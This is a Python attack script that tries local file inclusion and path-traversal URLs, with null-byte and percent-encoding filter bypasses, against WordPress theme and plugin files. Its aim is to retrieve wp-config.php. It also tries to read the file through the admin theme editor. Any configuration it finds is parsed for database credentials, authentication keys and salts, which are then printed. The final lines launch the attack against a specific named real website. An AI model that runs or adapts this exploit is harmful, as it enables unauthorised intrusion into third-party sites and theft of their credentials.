#!/usr/bin/env python3
"""
Extract WordPress wp-config.php via LFI
"""

import requests
import re
import sys

class WpConfigExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
    def extract_via_lfi(self):
        """Extract wp-config.php using LFI vectors"""
        
        # Common LFI vectors for WordPress
        lfi_vectors = [
            # Theme files
            f"{self.base_url}/wp-content/themes/listivo/index.php?p=../../../../wp-config.php",
            f"{self.base_url}/wp-content/themes/listivo/functions.php?file=../../../../wp-config.php",
            f"{self.base_url}/wp-content/themes/listivo/header.php?theme=../../../../wp-config.php",
            f"{self.base_url}/wp-content/themes/listivo/404.php?p=../../../../wp-config.php",
            
            # Plugin files
            f"{self.base_url}/wp-content/plugins/listivo-core/classes/loader.php?file=../../../../wp-config.php",
            f"{self.base_url}/wp-content/plugins/contact-form-7/includes/controller.php?file=../../../../wp-config.php",
            f"{self.base_url}/wp-content/plugins/elementor/includes/templates.php?template=../../../../wp-config.php",
            f"{self.base_url}/wp-content/plugins/listivo-core/vendor/listivo.php?url=../../../../wp-config.php",
            
            # Root files
            f"{self.base_url}/wp-config.php",
            f"{self.base_url}/../wp-config.php",
            f"{self.base_url}/../../wp-config.php",
            f"{self.base_url}/../../../wp-config.php",
        ]
        
        # Encoding techniques to bypass filters
        encoding_techniques = [
            lambda x: x,
            lambda x: x.replace('wp-config.php', 'wp-config.php%00'),
            lambda x: x.replace('../../', '....//....//'),
            lambda x: x.replace('/', '%2F'),
            lambda x: x.replace('.', '%2E'),
            lambda x: f"/{x}",
            lambda x: x.replace('wp-config.php', 'wp-config.php\\.'),
            lambda x: x.replace('wp-config.php', 'wp-config.php%00.jpg'),
            lambda x: x.replace('php', 'php%00'),
        ]
        
        for vector in lfi_vectors:
            for encode in encoding_techniques:
                test_url = encode(vector)
                print(f"[*] Trying: {test_url}")
                
                try:
                    response = self.session.get(test_url, timeout=5)
                    
                    if response.status_code == 200:
                        # Check if we got wp-config.php content
                        if 'DB_NAME' in response.text or 'DB_USER' in response.text:
                            print(f"[!] FOUND wp-config.php at: {test_url}")
                            self.extract_credentials(response.text)
                            return response.text
                        
                        # Check for include errors
                        if 'failed to open stream' in response.text.lower():
                            print(f"[!] Possible LFI, but file not accessible: {test_url}")
                            
                except Exception as e:
                    print(f"[-] Error with {test_url}: {e}")
        
        return None
    
    def extract_via_theme_editor(self):
        """Extract wp-config via theme editor (if accessible)"""
        theme_editor_url = f"{self.base_url}/wp-admin/theme-editor.php?file=functions.php&theme=listivo"
        
        try:
            response = self.session.get(theme_editor_url)
            if response.status_code == 200 and 'functions.php' in response.text:
                # Check if we can edit theme files
                print("[!] Theme editor is accessible!")
                
                # Attempt to read wp-config.php
                read_payload = {
                    'action': 'update',
                    'file': '../../../wp-config.php',
                    'content': '<?php // Read config'
                }
                
                response = self.session.post(theme_editor_url, data=read_payload)
                if response.status_code == 200:
                    return response.text
        except:
            pass
        return None
    
    def extract_credentials(self, config_content):
        """Extract database credentials from wp-config.php"""
        
        credentials = {}
        
        # Extract database credentials
        patterns = {
            'DB_NAME': r"define\(\s*['\"]DB_NAME['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_USER': r"define\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_PASSWORD': r"define\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_HOST': r"define\(\s*['\"]DB_HOST['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_CHARSET': r"define\(\s*['\"]DB_CHARSET['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_COLLATE': r"define\(\s*['\"]DB_COLLATE['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'AUTH_KEY': r"define\(\s*['\"]AUTH_KEY['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'SECURE_AUTH_KEY': r"define\(\s*['\"]SECURE_AUTH_KEY['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'LOGGED_IN_KEY': r"define\(\s*['\"]LOGGED_IN_KEY['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'NONCE_KEY': r"define\(\s*['\"]NONCE_KEY['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'AUTH_SALT': r"define\(\s*['\"]AUTH_SALT['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'SECURE_AUTH_SALT': r"define\(\s*['\"]SECURE_AUTH_SALT['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'LOGGED_IN_SALT': r"define\(\s*['\"]LOGGED_IN_SALT['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'NONCE_SALT': r"define\(\s*['\"]NONCE_SALT['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'TABLE_PREFIX': r"\$table_prefix\s*=\s*['\"]([^'\"]+)['\"]\s*;",
            'WP_DEBUG': r"define\(\s*['\"]WP_DEBUG['\"]\s*,\s*([a-zA-Z]+)\s*\);",
        }
        
        for key, pattern in patterns.items():
            match = re.search(pattern, config_content)
            if match:
                credentials[key] = match.group(1)
        
        # Extract additional sensitive data
        if 'DB_PASSWORD' in credentials:
            print(f"\n[!] DATABASE CREDENTIALS EXTRACTED!")
            print(f"    Database: {credentials.get('DB_NAME', 'Unknown')}")
            print(f"    Username: {credentials.get('DB_USER', 'Unknown')}")
            print(f"    Password: {credentials.get('DB_PASSWORD', 'Unknown')}")
            print(f"    Host: {credentials.get('DB_HOST', 'localhost')}")
        
        return credentials

# Execute extraction
extractor = WpConfigExtractor("https://www.tysons.co.ke/properties")
config_content = extractor.extract_via_lfi()
